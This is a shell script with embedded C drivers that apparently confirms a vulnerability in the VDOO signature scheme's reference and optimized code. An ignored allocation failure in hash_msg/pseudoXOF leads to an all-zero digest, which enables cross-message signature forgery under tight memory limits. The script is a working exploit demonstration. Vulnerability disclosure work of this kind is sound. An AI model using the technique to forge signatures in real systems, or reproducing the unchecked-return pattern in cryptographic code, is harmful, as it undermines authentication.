#!/bin/sh
# sign-33-13: VDOO's hash_msg() (utils.c:13-17) discards the return status of contest
# helper auxfunc.c:pseudoXOF(). When pseudoXOF's attacker-sized input copy
# (m_len + 4 B at auxfunc.c:486) or output buffer (63/66/126/226 B at :493) fails,
# pseudoXOF returns MEMORY_ALLOCATION_FAILED without writing its output.
# Because api.c:24,45 zero-initializes digest[HASH_LEN] = {0}:
#   - VDOO's own SIG_AlgorithmInstance.c:45,73 malloc checks return -1 cleanly.
#   - A single-side outer pseudoXOF failure never breaks an unfaulted counterparty
#     through SIG_AlgorithmInstance.h (signer-only signs 0^32 -> rejected -1 by
#     unfaulted verifier; verifier-only checks 0^32 -> rejects -1 honest signature).
#   - When both signer and verifier fail outer pseudoXOF (reproduced deterministically
#     with ZERO fault injection under RLIMIT_AS on 128 MiB messages where
#     SIG_AlgorithmInstance.c's sm buffer fits while pseudoXOF's m_len + 4 copy does
#     not), sig_sign returns 0 signing 0^32 and sig_verify accepts that signature for
#     any other long message.
#   - Direct internal vdoo_verify() (vdoo_verif.c:82-101) leaves correct[VDOO_M_BYTE]
#     uninitialized on the stack and retains stale correct on inner pseudoXOF OOM.
#
# Checks source lines across all 6 VDOO trees, runs wrapped-malloc tests across
# Ref & Opt vdoo_128 and Ref & Opt vdoo_256/vdoo_512 (reusing Opt's byte-identical
# keypair for Ref 256/512 in default mode to keep runtime <= 25 s; NGCC_LONG=1 runs
# Ref 256/512's own sig_keygen and verifies byte-identity), and runs zero-injection
# RLIMIT_AS 128 MiB cross-message forgery in Ref & Opt vdoo_128.
set -u
here=$(cd "$(dirname "$0")" && pwd) || exit 2
cd "${NGCC_ROOT:-$here/..}" || exit 2
ID=sign-33-13
CC=${CC:-gcc}
command -v "$CC" >/dev/null 2>&1 || { echo "SKIP $ID: $CC unavailable"; exit 77; }

V="sign-33/Implementation"
bad() { echo "NOT CONFIRMED $ID: $1"; exit 1; }

# 1. Source verification across all 6 VDOO trees
n_trees=0
for impl in Reference_Implementation Optimzed_Implementation; do
    for lvl in 128 256 512; do
        d="$V/$impl/vdoo_$lvl"
        [ -d "$d" ] || bad "missing directory $d"
        grep -Fq 'pseudoXOF(output_len * 8, input, input_len * 8, output);' "$d/utils.c" &&
            grep -Fq 'cascade_msg_ct = (unsigned char *)malloc((msg_len_bits + 7) / 8 + 4);' "$d/auxfunc.c" &&
            grep -Fq 'K = (unsigned char *)malloc((output_len_bits + 255) / 8);' "$d/auxfunc.c" &&
            grep -Fq 'return MEMORY_ALLOCATION_FAILED;' "$d/auxfunc.c" &&
            grep -Fq 'unsigned char digest[HASH_LEN] = {0};' "$d/api.c" &&
            grep -Fq 'hash_msg(digest, HASH_LEN, m, mlen);' "$d/api.c" &&
            grep -Fq 'hash_msg(digest, HASH_LEN, sm, msg_len);' "$d/api.c" &&
            grep -Fq 'sm = (unsigned char*)malloc(m_len_bytes + CRYPTO_BYTES);' "$d/SIG_AlgorithmInstance.c" &&
            grep -Fq 'sm = (unsigned char*)malloc(m_len_bytes + sn_len_bytes);' "$d/SIG_AlgorithmInstance.c" &&
            grep -Fq 'if (sm == NULL)' "$d/SIG_AlgorithmInstance.c" &&
            grep -Fq 'hash_msg(d, VDOO_M_BYTE, digest_salt, HASH_LEN + SALT_BYTES);' "$d/vdoo_sign.c" &&
            grep -Fq 'unsigned char correct[VDOO_M_BYTE];' "$d/vdoo_verif.c" &&
            grep -Fq 'hash_msg(correct, VDOO_M_BYTE, digest_salt, HASH_LEN + SALT_BYTES);' "$d/vdoo_verif.c" ||
            bad "$d source differs from expected vulnerable pattern"
        if grep -Eq '\b(malloc|calloc|realloc|pseudoXOF|hash_msg)\b' "$d/vdoo_keypair.c"; then
            bad "$d/vdoo_keypair.c unexpectedly allocates or calls hash_msg/pseudoXOF"
        fi
        n_trees=$((n_trees + 1))
    done
done
[ "$n_trees" -eq 6 ] || bad "expected 6 VDOO trees, checked $n_trees"
echo "source: unchecked hash_msg/pseudoXOF pattern, checked SIG_AlgorithmInstance mallocs, and allocation-free vdoo_keypair.c verified in all $n_trees/6 VDOO trees"

tmp=$(mktemp -d) || exit 2
trap 'rm -rf -- "$tmp"' EXIT HUP INT TERM

# Driver 1: wrapped-malloc checks (wrapper malloc check, single-side controls,
# dual outer OOM cross-message forgery, and direct vdoo_verify inner-OOM stale correct)
cat > "$tmp/drv_wrap.c" <<'EOF'
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "SIG_AlgorithmInstance.h"
#include "api.h"
#include "drng.h"
#include "vdoo_config.h"
#include "vdoo_verif.h"

DRNG_ctx drng_algorithm;

void *__real_malloc(size_t size);

static volatile int g_track = 0;
static volatile size_t g_calls = 0;
static volatile size_t g_fail_at = 0;
static volatile size_t g_failed = 0;
static volatile size_t g_failed_size = 0;

void *__wrap_malloc(size_t size) {
    if (g_track) {
        g_calls++;
        if (g_fail_at != 0 && g_calls == g_fail_at) {
            g_failed++;
            g_failed_size = size;
            return NULL;
        }
    }
    return __real_malloc(size);
}

static void arm_fail_at(size_t idx) {
    g_track = 1;
    g_calls = 0;
    g_fail_at = idx;
    g_failed = 0;
    g_failed_size = 0;
}

static void disarm(void) {
    g_track = 0;
}

/* Two back-to-back direct vdoo_verify() calls at identical stack depth with
 * no intervening function call, so correct[VDOO_M_BYTE] occupies the exact
 * same uninitialized stack bytes on the second call. */
__attribute__((noinline))
static void run_direct_vdoo_verify_pair(const uint8_t *d1, const uint8_t *d2,
                                        const uint8_t *sig, const pk_t *pk,
                                        int *r1, int *r2) {
    *r1 = vdoo_verify(d1, sig, pk);
    g_calls = 0;
    g_fail_at = 1;
    g_failed = 0;
    g_failed_size = 0;
    g_track = 1;
    *r2 = vdoo_verify(d2, sig, pk);
    g_track = 0;
}

int main(int argc, char **argv) {
    const unsigned long long pk_cap = sig_get_pk_len_bytes();
    const unsigned long long sk_cap = sig_get_sk_len_bytes();
    const unsigned long long sn_cap = sig_get_sn_len_bytes();

    uint8_t *pk = __real_malloc(pk_cap);
    uint8_t *sk = __real_malloc(sk_cap);
    uint8_t *sn_honest = __real_malloc(sn_cap);
    uint8_t *sn_oom_in = __real_malloc(sn_cap);
    uint8_t *sn_oom_k  = __real_malloc(sn_cap);
    uint8_t *sn_tmp    = __real_malloc(sn_cap);
    if (!pk || !sk || !sn_honest || !sn_oom_in || !sn_oom_k || !sn_tmp) return 2;

    unsigned long long pkl = pk_cap, skl = sk_cap;
    const char *mode = (argc >= 2) ? argv[1] : "gen";
    const char *keyfile = (argc >= 3) ? argv[2] : NULL;

    if (strcmp(mode, "load") == 0 && keyfile) {
        FILE *f = fopen(keyfile, "rb");
        if (!f) { fprintf(stderr, "cannot open %s\n", keyfile); return 2; }
        size_t r1 = fread(pk, 1, pk_cap, f);
        size_t r2 = fread(sk, 1, sk_cap, f);
        fclose(f);
        if (r1 != pk_cap || r2 != sk_cap) return 2;
    } else {
        if (sig_keygen(pk, &pkl, sk, &skl) != 0) return 2;
        if (strcmp(mode, "save") == 0 && keyfile) {
            FILE *f = fopen(keyfile, "wb");
            if (!f) return 2;
            fwrite(pk, 1, pkl, f);
            fwrite(sk, 1, skl, f);
            fclose(f);
        } else if (strcmp(mode, "cmp") == 0 && keyfile) {
            FILE *f = fopen(keyfile, "rb");
            if (!f) return 2;
            uint8_t *pk_ref = __real_malloc(pk_cap);
            uint8_t *sk_ref = __real_malloc(sk_cap);
            size_t r1 = fread(pk_ref, 1, pk_cap, f);
            size_t r2 = fread(sk_ref, 1, sk_cap, f);
            fclose(f);
            int same = (r1 == pk_cap && r2 == sk_cap &&
                        memcmp(pk, pk_ref, pk_cap) == 0 &&
                        memcmp(sk, sk_ref, sk_cap) == 0);
            free(pk_ref); free(sk_ref);
            if (!same) {
                fprintf(stderr, "%s: keypair differs from %s\n", TREE_LABEL, keyfile);
                return 1;
            }
        }
    }

    unsigned char m1[40] = "VDOO message one for hash_msg OOM check!";
    unsigned char m2[40] = "VDOO message TWO completely different!!!";
    const unsigned long long mlen = 40;
    const size_t expected_sm = (size_t)(mlen + sn_cap);
    const size_t expected_outer_in = (size_t)(mlen + 4);
    const size_t expected_outer_k = (HASH_LEN * 8 + 255) / 8;  /* 63 B */
    const size_t expected_inner_in = HASH_LEN + SALT_BYTES + 4; /* 52 B */

    /* 0. Honest baseline */
    unsigned long long snl_h = sn_cap;
    int rc_hs = sig_sign(sk, skl, m1, mlen, sn_honest, &snl_h);
    int rc_hv1 = sig_verify(pk, pkl, sn_honest, snl_h, m1, mlen);
    int rc_hv2 = sig_verify(pk, pkl, sn_honest, snl_h, m2, mlen);

    /* (a) SIG_AlgorithmInstance.c wrapper malloc failure (call #1) returns -1 cleanly */
    unsigned long long snl_tmp = sn_cap;
    arm_fail_at(1);
    int rc_wrap_sign = sig_sign(sk, skl, m1, mlen, sn_tmp, &snl_tmp);
    disarm();
    size_t wrap_sign_sz = g_failed_size;

    arm_fail_at(1);
    int rc_wrap_ver = sig_verify(pk, pkl, sn_honest, snl_h, m1, mlen);
    disarm();
    size_t wrap_ver_sz = g_failed_size;

    /* (b) Outer pseudoXOF cascade_msg_ct (m_len + 4 B, call #2) failure */
    unsigned long long snl_oom = sn_cap;
    arm_fail_at(2);
    int rc_sign_oom = sig_sign(sk, skl, m1, mlen, sn_oom_in, &snl_oom);
    disarm();
    size_t sign_oom_sz = g_failed_size;

    /* Single-side negative controls via SIG_AlgorithmInstance.h */
    int rc_unfault_ver_m1 = sig_verify(pk, pkl, sn_oom_in, snl_oom, m1, mlen);
    int rc_unfault_ver_m2 = sig_verify(pk, pkl, sn_oom_in, snl_oom, m2, mlen);

    arm_fail_at(2);
    int rc_ver_only_honest_m1 = sig_verify(pk, pkl, sn_honest, snl_h, m1, mlen);
    disarm();
    size_t ver_only_sz = g_failed_size;

    arm_fail_at(2);
    int rc_ver_only_honest_m2 = sig_verify(pk, pkl, sn_honest, snl_h, m2, mlen);
    disarm();

    /* Dual outer OOM: memory-limited verifier accepts sn_oom_in on distinct m2 */
    arm_fail_at(2);
    int rc_dual_m2 = sig_verify(pk, pkl, sn_oom_in, snl_oom, m2, mlen);
    disarm();
    size_t dual_ver_sz = g_failed_size;

    /* Also check outer K allocation failure (63 B, call #3) produces same 0^32 digest */
    unsigned long long snl_k = sn_cap;
    arm_fail_at(3);
    int rc_sign_k = sig_sign(sk, skl, m1, mlen, sn_oom_k, &snl_k);
    disarm();
    size_t sign_k_sz = g_failed_size;
    arm_fail_at(3);
    int rc_dual_k_m2 = sig_verify(pk, pkl, sn_oom_k, snl_k, m2, mlen);
    disarm();
    size_t ver_k_sz = g_failed_size;

    /* Inner OOM via sig_verify API (call #4 = 52 B) after honest verify: outer hash_msg
     * runs right before vdoo_verify and clobbers the stack frame */
    int rc_api_pre = sig_verify(pk, pkl, sn_honest, snl_h, m1, mlen);
    arm_fail_at(4);
    int rc_api_inner = sig_verify(pk, pkl, sn_honest, snl_h, m2, mlen);
    disarm();
    size_t api_inner_sz = g_failed_size;

    /* Direct internal vdoo_verify back-to-back with inner OOM (call #1 = 52 B) */
    uint8_t d1[HASH_LEN], d2[HASH_LEN];
    hash_msg(d1, HASH_LEN, m1, mlen);
    hash_msg(d2, HASH_LEN, m2, mlen);
    int rc_dir_unfault_m2 = vdoo_verify(d2, sn_honest, (const pk_t *)pk);
    int rc_dir_m1 = -1, rc_dir_stale_m2 = -1;
    run_direct_vdoo_verify_pair(d1, d2, sn_honest, (const pk_t *)pk, &rc_dir_m1, &rc_dir_stale_m2);
    size_t dir_inner_sz = g_failed_size;

    printf("%s:\n", TREE_LABEL);
    printf("  honest:      sign=%d ver(m1)=%d ver(m2)=%d\n", rc_hs, rc_hv1, rc_hv2);
    printf("  wrapper_oom: sign=%d(%zuB) ver=%d(%zuB)\n",
           rc_wrap_sign, wrap_sign_sz, rc_wrap_ver, wrap_ver_sz);
    printf("  single_side: signer_oom=%d(%zuB)->unfault_ver(m1,m2)=(%d,%d); "
           "verifier_oom(%zuB)_on_honest(m1,m2)=(%d,%d)\n",
           rc_sign_oom, sign_oom_sz, rc_unfault_ver_m1, rc_unfault_ver_m2,
           ver_only_sz, rc_ver_only_honest_m1, rc_ver_only_honest_m2);
    printf("  dual_oom:    in(%zuB)->ver(m2)=%d; K(%zuB/%zuB)->sign=%d,ver(m2)=%d\n",
           dual_ver_sz, rc_dual_m2, sign_k_sz, ver_k_sz, rc_sign_k, rc_dual_k_m2);
    printf("  inner_oom:   api_pre=%d api_inner(%zuB)=%d; "
           "direct_vdoo_verify unfault(m2)=%d pre(m1)=%d stale_oom(%zuB,m2)=%d\n",
           rc_api_pre, api_inner_sz, rc_api_inner,
           rc_dir_unfault_m2, rc_dir_m1, dir_inner_sz, rc_dir_stale_m2);

    int ok = (rc_hs == 0 && rc_hv1 == 0 && rc_hv2 == -1 &&
              rc_wrap_sign == -1 && wrap_sign_sz == expected_sm &&
              rc_wrap_ver == -1 && wrap_ver_sz == expected_sm &&
              rc_sign_oom == 0 && sign_oom_sz == expected_outer_in &&
              rc_unfault_ver_m1 == -1 && rc_unfault_ver_m2 == -1 &&
              ver_only_sz == expected_outer_in &&
              rc_ver_only_honest_m1 == -1 && rc_ver_only_honest_m2 == -1 &&
              dual_ver_sz == expected_outer_in && rc_dual_m2 == 0 &&
              rc_sign_k == 0 && sign_k_sz == expected_outer_k &&
              ver_k_sz == expected_outer_k && rc_dual_k_m2 == 0 &&
              rc_api_pre == 0 && api_inner_sz == expected_inner_in && rc_api_inner == -1 &&
              rc_dir_unfault_m2 == -1 && rc_dir_m1 == 0 &&
              dir_inner_sz == expected_inner_in && rc_dir_stale_m2 == 0);

    free(pk); free(sk); free(sn_honest); free(sn_oom_in); free(sn_oom_k); free(sn_tmp);
    return ok ? 0 : 1;
}
EOF

# Driver 2: ZERO fault injection (no --wrap=malloc!) RLIMIT_AS reproduction on 128 MiB messages
cat > "$tmp/drv_rlimit.c" <<'EOF'
#define _POSIX_C_SOURCE 200809L
#include <errno.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/wait.h>
#include <unistd.h>

#include "SIG_AlgorithmInstance.h"
#include "drng.h"

DRNG_ctx drng_algorithm;

static int set_tight_as_limit(size_t msg_bytes) {
    unsigned long vsize_pages = 0;
    FILE *f = fopen("/proc/self/statm", "r");
    if (!f) return -1;
    if (fscanf(f, "%lu", &vsize_pages) != 1) { fclose(f); return -1; }
    fclose(f);
    long ps = sysconf(_SC_PAGESIZE);
    if (ps <= 0) ps = 4096;
    /* Allow SIG_AlgorithmInstance.c's sm buffer (~msg_bytes + CRYPTO_BYTES) plus
     * 64 MiB headroom for inner small allocations, while denying pseudoXOF's second
     * msg_bytes + 4 byte allocation. */
    size_t cur_bytes = (size_t)vsize_pages * (size_t)ps;
    struct rlimit rl;
    rl.rlim_cur = rl.rlim_max = (rlim_t)(cur_bytes + msg_bytes + ((size_t)64 << 20));
    return setrlimit(RLIMIT_AS, &rl);
}

static int run_bounded_sign(const uint8_t *sk, unsigned long long skl,
                            size_t big, uint8_t fill,
                            uint8_t *sn_out, unsigned long long sn_cap,
                            unsigned long long *snl_out) {
    int pfd[2];
    if (pipe(pfd) != 0) return -99;
    pid_t pid = fork();
    if (pid < 0) return -99;
    if (pid == 0) {
        close(pfd[0]);
        uint8_t *m = malloc(big);
        uint8_t *sn = malloc(sn_cap);
        if (!m || !sn) _exit(91);
        memset(m, fill, big);
        if (set_tight_as_limit(big) != 0) _exit(92);
        unsigned long long snl = sn_cap;
        int rc = sig_sign((unsigned char *)sk, skl, m, (unsigned long long)big, sn, &snl);
        int hdr[2] = { rc, (int)snl };
        ssize_t w1 = write(pfd[1], hdr, sizeof(hdr));
        ssize_t w2 = (rc == 0) ? write(pfd[1], sn, (size_t)snl) : 0;
        (void)w1; (void)w2;
        close(pfd[1]);
        _exit(0);
    }
    close(pfd[1]);
    int hdr[2] = { -98, 0 };
    ssize_t r1 = read(pfd[0], hdr, sizeof(hdr));
    if (r1 == (ssize_t)sizeof(hdr) && hdr[0] == 0 && hdr[1] > 0 && (unsigned long long)hdr[1] <= sn_cap) {
        size_t got = 0;
        while (got < (size_t)hdr[1]) {
            ssize_t n = read(pfd[0], sn_out + got, (size_t)hdr[1] - got);
            if (n <= 0) break;
            got += (size_t)n;
        }
        *snl_out = (unsigned long long)got;
    }
    close(pfd[0]);
    int st = 0;
    waitpid(pid, &st, 0);
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0) return -97;
    return hdr[0];
}

static int run_bounded_verify(const uint8_t *pk, unsigned long long pkl,
                              const uint8_t *sn, unsigned long long snl,
                              size_t big, uint8_t fill) {
    int pfd[2];
    if (pipe(pfd) != 0) return -99;
    pid_t pid = fork();
    if (pid < 0) return -99;
    if (pid == 0) {
        close(pfd[0]);
        uint8_t *m = malloc(big);
        if (!m) _exit(91);
        memset(m, fill, big);
        if (set_tight_as_limit(big) != 0) _exit(92);
        int rc = sig_verify((unsigned char *)pk, pkl,
                            (unsigned char *)sn, snl,
                            m, (unsigned long long)big);
        ssize_t w = write(pfd[1], &rc, sizeof(rc));
        (void)w;
        close(pfd[1]);
        _exit(0);
    }
    close(pfd[1]);
    int rc = -98;
    ssize_t r = read(pfd[0], &rc, sizeof(rc));
    close(pfd[0]);
    int st = 0;
    waitpid(pid, &st, 0);
    if (!WIFEXITED(st) || WEXITSTATUS(st) != 0 || r != (ssize_t)sizeof(rc)) return -97;
    return rc;
}

int main(void) {
    const size_t big = (size_t)128 << 20; /* 128 MiB */
    const unsigned long long pk_cap = sig_get_pk_len_bytes();
    const unsigned long long sk_cap = sig_get_sk_len_bytes();
    const unsigned long long sn_cap = sig_get_sn_len_bytes();

    uint8_t *pk = malloc(pk_cap);
    uint8_t *sk = malloc(sk_cap);
    uint8_t *sn_rlim = malloc(sn_cap);
    uint8_t *sn_rlim_flip = malloc(sn_cap);
    uint8_t *sn_honest = malloc(sn_cap);
    if (!pk || !sk || !sn_rlim || !sn_rlim_flip || !sn_honest) return 2;

    unsigned long long pkl = pk_cap, skl = sk_cap, snl_rlim = 0, snl_h = sn_cap;
    if (sig_keygen(pk, &pkl, sk, &skl) != 0) return 2;

    /* 1. RLIMIT_AS-bounded signer signs 128 MiB m1 (0x41) with ZERO fault injection */
    int rc_rlim_sign = run_bounded_sign(sk, skl, big, 0x41, sn_rlim, sn_cap, &snl_rlim);
    memcpy(sn_rlim_flip, sn_rlim, sn_cap);
    sn_rlim_flip[0] ^= 0x01;

    /* 2. RLIMIT_AS-bounded verifier in fresh child accepts sn_rlim on distinct 128 MiB m2 (0x42) */
    int rc_rlim_ver_m2 = run_bounded_verify(pk, pkl, sn_rlim, snl_rlim, big, 0x42);
    /* Control: 1-bit flipped signature still rejected under RLIMIT_AS */
    int rc_rlim_ver_flip = run_bounded_verify(pk, pkl, sn_rlim_flip, snl_rlim, big, 0x42);

    /* 3. Unlimited verifier rejects sn_rlim on both m1 and m2; honest 128 MiB sig passes unlimited m1 */
    uint8_t *mbuf = malloc(big);
    if (!mbuf) return 2;
    memset(mbuf, 0x41, big);
    int rc_unlim_ver_m1 = sig_verify(pk, pkl, sn_rlim, snl_rlim, mbuf, (unsigned long long)big);
    int rc_honest_sign = sig_sign(sk, skl, mbuf, (unsigned long long)big, sn_honest, &snl_h);
    int rc_honest_unlim_m1 = sig_verify(pk, pkl, sn_honest, snl_h, mbuf, (unsigned long long)big);
    memset(mbuf, 0x42, big);
    int rc_unlim_ver_m2 = sig_verify(pk, pkl, sn_rlim, snl_rlim, mbuf, (unsigned long long)big);
    int rc_honest_unlim_m2 = sig_verify(pk, pkl, sn_honest, snl_h, mbuf, (unsigned long long)big);
    free(mbuf);

    /* 4. Single-side control under RLIMIT_AS: bounded verifier rejects honest 128 MiB sig */
    int rc_rlim_ver_honest_m1 = run_bounded_verify(pk, pkl, sn_honest, snl_h, big, 0x41);

    printf("%s (zero-injection RLIMIT_AS, 128 MiB):\n", TREE_LABEL);
    printf("  rlimit_sign(m1)=%d unlim_ver(m1)=%d unlim_ver(m2)=%d "
           "rlimit_ver(m2)=%d rlimit_ver(flip)=%d\n",
           rc_rlim_sign, rc_unlim_ver_m1, rc_unlim_ver_m2,
           rc_rlim_ver_m2, rc_rlim_ver_flip);
    printf("  honest_128MiB: sign=%d unlim_ver(m1)=%d unlim_ver(m2)=%d rlimit_ver(m1)=%d\n",
           rc_honest_sign, rc_honest_unlim_m1, rc_honest_unlim_m2, rc_rlim_ver_honest_m1);

    int ok = (rc_rlim_sign == 0 && snl_rlim == sn_cap &&
              rc_unlim_ver_m1 == -1 && rc_unlim_ver_m2 == -1 &&
              rc_rlim_ver_m2 == 0 && rc_rlim_ver_flip == -1 &&
              rc_honest_sign == 0 && rc_honest_unlim_m1 == 0 &&
              rc_honest_unlim_m2 == -1 && rc_rlim_ver_honest_m1 == -1);

    free(pk); free(sk); free(sn_rlim); free(sn_rlim_flip); free(sn_honest);
    return ok ? 0 : 1;
}
EOF

REF_SRCS="auxfunc.c blas_comm.c drng.c parallel_matrix_op.c rng.c utils.c api.c SIG_AlgorithmInstance.c vdoo_keypair.c vdoo_sign.c vdoo_verif.c"
OPT_SRCS="$REF_SRCS gf16.c"

has_avx2=0
grep -qw avx2 /proc/cpuinfo 2>/dev/null && has_avx2=1

build_vdoo() {
    impl=$1; lvl=$2; kind=$3; outbin=$4; label=$5
    d="$V/$impl/vdoo_$lvl"
    if [ "$impl" = "Reference_Implementation" ]; then
        cflags="-O2 -std=c99 -w -DVDOO_$lvl"
        srcs=$REF_SRCS
    else
        cflags="-O3 -march=x86-64 -mavx2 -mtune=native -fomit-frame-pointer -std=c99 -w -DVDOO_$lvl"
        srcs=$OPT_SRCS
    fi
    files=""
    for s in $srcs; do files="$files $d/$s"; done
    if [ "$kind" = "wrap" ]; then
        # shellcheck disable=SC2086
        "$CC" $cflags -I"$d" -DTREE_LABEL="\"$label\"" -Wl,--wrap=malloc \
            -o "$outbin" "$tmp/drv_wrap.c" $files > "$outbin.log" 2>&1
    else
        # Zero linker wrappers for pure RLIMIT_AS test
        # shellcheck disable=SC2086
        "$CC" $cflags -I"$d" -DTREE_LABEL="\"$label\"" \
            -o "$outbin" "$tmp/drv_rlimit.c" $files > "$outbin.log" 2>&1
    fi
}

# Build all required binaries in parallel
build_vdoo Reference_Implementation 128 wrap   "$tmp/wrap_ref_128" "ref_vdoo_128" &
build_vdoo Reference_Implementation 128 rlimit "$tmp/rlim_ref_128" "ref_vdoo_128" &
build_vdoo Reference_Implementation 256 wrap   "$tmp/wrap_ref_256" "ref_vdoo_256" &
build_vdoo Reference_Implementation 512 wrap   "$tmp/wrap_ref_512" "ref_vdoo_512" &
if [ "$has_avx2" -eq 1 ]; then
    build_vdoo Optimzed_Implementation 128 wrap   "$tmp/wrap_opt_128" "opt_vdoo_128" &
    build_vdoo Optimzed_Implementation 128 rlimit "$tmp/rlim_opt_128" "opt_vdoo_128" &
    build_vdoo Optimzed_Implementation 256 wrap   "$tmp/wrap_opt_256" "opt_vdoo_256" &
    build_vdoo Optimzed_Implementation 512 wrap   "$tmp/wrap_opt_512" "opt_vdoo_512" &
else
    echo "NOTE $ID: CPU lacks AVX2; skipping Optimzed_Implementation AVX2 runtime builds"
fi
wait

status=0
check_bin() {
    if [ ! -x "$1" ]; then
        cat "$1.log"
        echo "NOT CONFIRMED $ID $2: build failed"
        status=1
        return 1
    fi
    return 0
}

# Run fast keygen-bearing jobs in parallel where safe (suppressing auxfunc stderr noise cleanly)
if [ "$has_avx2" -eq 1 ]; then
    check_bin "$tmp/wrap_opt_128" opt_vdoo_128 && "$tmp/wrap_opt_128" save "$tmp/key_128.bin" > "$tmp/out_wrap_opt_128" 2>/dev/null &
    p_opt128=$!
    check_bin "$tmp/wrap_opt_256" opt_vdoo_256 && "$tmp/wrap_opt_256" save "$tmp/key_256.bin" > "$tmp/out_wrap_opt_256" 2>/dev/null &
    p_opt256=$!
    check_bin "$tmp/wrap_opt_512" opt_vdoo_512 && "$tmp/wrap_opt_512" save "$tmp/key_512.bin" > "$tmp/out_wrap_opt_512" 2>/dev/null &
    p_opt512=$!
    check_bin "$tmp/rlim_ref_128" rlim_ref_128 && "$tmp/rlim_ref_128" > "$tmp/out_rlim_ref_128" 2>/dev/null &
    p_rref128=$!
    check_bin "$tmp/rlim_opt_128" rlim_opt_128 && "$tmp/rlim_opt_128" > "$tmp/out_rlim_opt_128" 2>/dev/null &
    p_ropt128=$!

    # Wait for opt_128 so ref_128 verifies keypair byte-identity against opt_128
    wait "$p_opt128"; rc_opt128=$?
    cat "$tmp/out_wrap_opt_128"
    [ "$rc_opt128" -eq 0 ] || { echo "NOT CONFIRMED $ID opt_vdoo_128: failed (rc=$rc_opt128)"; status=1; }

    if check_bin "$tmp/wrap_ref_128" ref_vdoo_128; then
        "$tmp/wrap_ref_128" cmp "$tmp/key_128.bin" > "$tmp/out_wrap_ref_128" 2>/dev/null
        rc_ref128=$?
        cat "$tmp/out_wrap_ref_128"
        [ "$rc_ref128" -eq 0 ] || { echo "NOT CONFIRMED $ID ref_vdoo_128: failed (rc=$rc_ref128)"; status=1; }
    fi

    wait "$p_opt256"; rc_opt256=$?
    cat "$tmp/out_wrap_opt_256"
    [ "$rc_opt256" -eq 0 ] || { echo "NOT CONFIRMED $ID opt_vdoo_256: failed (rc=$rc_opt256)"; status=1; }

    if check_bin "$tmp/wrap_ref_256" ref_vdoo_256; then
        ref256_mode=load
        [ "${NGCC_LONG:-0}" = 1 ] && ref256_mode=cmp
        "$tmp/wrap_ref_256" "$ref256_mode" "$tmp/key_256.bin" > "$tmp/out_wrap_ref_256" 2>/dev/null
        rc_ref256=$?
        cat "$tmp/out_wrap_ref_256"
        [ "$rc_ref256" -eq 0 ] || { echo "NOT CONFIRMED $ID ref_vdoo_256: failed (rc=$rc_ref256)"; status=1; }
    fi

    wait "$p_opt512"; rc_opt512=$?
    cat "$tmp/out_wrap_opt_512"
    [ "$rc_opt512" -eq 0 ] || { echo "NOT CONFIRMED $ID opt_vdoo_512: failed (rc=$rc_opt512)"; status=1; }

    if check_bin "$tmp/wrap_ref_512" ref_vdoo_512; then
        ref512_mode=load
        [ "${NGCC_LONG:-0}" = 1 ] && ref512_mode=cmp
        "$tmp/wrap_ref_512" "$ref512_mode" "$tmp/key_512.bin" > "$tmp/out_wrap_ref_512" 2>/dev/null
        rc_ref512=$?
        cat "$tmp/out_wrap_ref_512"
        [ "$rc_ref512" -eq 0 ] || { echo "NOT CONFIRMED $ID ref_vdoo_512: failed (rc=$rc_ref512)"; status=1; }
    fi

    wait "$p_rref128"; rc_rref128=$?
    cat "$tmp/out_rlim_ref_128"
    [ "$rc_rref128" -eq 0 ] || { echo "NOT CONFIRMED $ID rlim_ref_128: failed (rc=$rc_rref128)"; status=1; }

    wait "$p_ropt128"; rc_ropt128=$?
    cat "$tmp/out_rlim_opt_128"
    [ "$rc_ropt128" -eq 0 ] || { echo "NOT CONFIRMED $ID rlim_opt_128: failed (rc=$rc_ropt128)"; status=1; }
else
    for lvl in 128 256 512; do
        if check_bin "$tmp/wrap_ref_$lvl" "ref_vdoo_$lvl"; then
            "$tmp/wrap_ref_$lvl" gen > "$tmp/out_wrap_ref_$lvl" 2>/dev/null
            rc=$?
            cat "$tmp/out_wrap_ref_$lvl"
            [ "$rc" -eq 0 ] || { echo "NOT CONFIRMED $ID ref_vdoo_$lvl: failed (rc=$rc)"; status=1; }
        fi
    done
    if check_bin "$tmp/rlim_ref_128" rlim_ref_128; then
        "$tmp/rlim_ref_128" > "$tmp/out_rlim_ref_128" 2>/dev/null
        rc=$?
        cat "$tmp/out_rlim_ref_128"
        [ "$rc" -eq 0 ] || { echo "NOT CONFIRMED $ID rlim_ref_128: failed (rc=$rc)"; status=1; }
    fi
fi

if [ "$status" -eq 0 ]; then
    echo "ATTACK $ID VDOO CONFIRMED: hash_msg discards pseudoXOF allocation failure, yielding zero-injection RLIMIT_AS cross-message forgeries on 128 MiB messages while single-side controls reject and wrapper mallocs fail cleanly"
else
    echo "NOT CONFIRMED $ID: one or more checks failed"
fi
exit "$status"
